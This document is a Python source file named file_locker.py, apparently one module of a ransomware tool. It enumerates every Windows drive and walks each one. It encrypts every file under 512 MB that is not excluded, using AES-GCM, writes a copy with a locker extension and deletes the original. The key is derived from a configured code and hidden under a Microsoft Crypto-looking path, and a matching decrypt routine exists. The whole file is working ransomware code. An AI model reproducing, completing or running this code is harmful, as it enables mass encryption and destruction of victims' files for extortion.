# file_locker.py
import os, hashlib, secrets, threading, time, string
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from config import LOCKER_CODE, LOCKER_EXT, LOCKER_SKIP_DIRS, LOCKER_PROTECTED, LOCAL

KEY_FILE = os.path.join(LOCAL, "Microsoft", "Crypto", "locker.key")
NONCE_SIZE = 12
MAX_SIZE = 512 * 1024 * 1024

_lock = threading.Lock()

def _load_or_create_key() -> bytes:
    os.makedirs(os.path.dirname(KEY_FILE), exist_ok=True)
    if os.path.exists(KEY_FILE):
        try:
            blob = open(KEY_FILE, "rb").read()
            if len(blob) >= 32:
                return blob[:32]
        except Exception:
            pass
    # ключ = sha256(код) + соль 32 байта
    key = hashlib.sha256(LOCKER_CODE.encode()).digest()
    salt = secrets.token_bytes(32)
    with open(KEY_FILE, "wb") as f:
        f.write(key + salt)
    return key

def _drives():
    return [f"{d}:\\" for d in string.ascii_uppercase if os.path.exists(f"{d}:\\")]

def _skip(path: str) -> bool:
    parts = path.lower().replace("\\", "/").split("/")
    if any(p in LOCKER_SKIP_DIRS for p in parts):
        return True
    if os.path.basename(path).lower() in LOCKER_PROTECTED:
        return True
    if path.lower().endswith(LOCKER_EXT):
        return True
    return False

def _encrypt_one(path: str, aes: AESGCM) -> bool:
    try:
        if _skip(path):
            return False
        size = os.path.getsize(path)
        if size == 0 or size > MAX_SIZE:
            return False
        data = open(path, "rb").read()
        nonce = os.urandom(NONCE_SIZE)
        ct = aes.encrypt(nonce, data, None)
        out = path + LOCKER_EXT
        with open(out, "wb") as f:
            f.write(nonce)
            f.write(ct)
        os.remove(path)
        return True
    except Exception:
        return False

def _decrypt_one(path: str, aes: AESGCM) -> bool:
    try:
        if not path.lower().endswith(LOCKER_EXT):
            return False
        blob = open(path, "rb").read()
        nonce = blob[:NONCE_SIZE]
        ct = blob[NONCE_SIZE:]
        data = aes.decrypt(nonce, ct, None)
        out = path[:-len(LOCKER_EXT)]
        with open(out, "wb") as f:
            f.write(data)
        os.remove(path)
        return True
    except Exception:
        return False

def encrypt_all() -> int:
    key = _load_or_create_key()
    aes = AESGCM(key)
    count = 0
    for drv in _drives():
        for root, dirs, files in os.walk(drv, topdown=True):
            dirs[:] = [d for d in dirs if not _skip(os.path.join(root, d))]
            for fn in files:
                fp = os.path.join(root, fn)
                if _encrypt_one(fp, aes):
                    count += 1
    return count

def decrypt_all() -> int:
    key = _load_or_create_key()
    aes = AESGCM(key)
    count = 0
    for drv in _drives():
        for root, dirs, files in os.walk(drv, topdown=True):
            for fn in files:
                fp = os.path.join(root, fn)
                if _decrypt_one(fp, aes):
                    count += 1
    return count
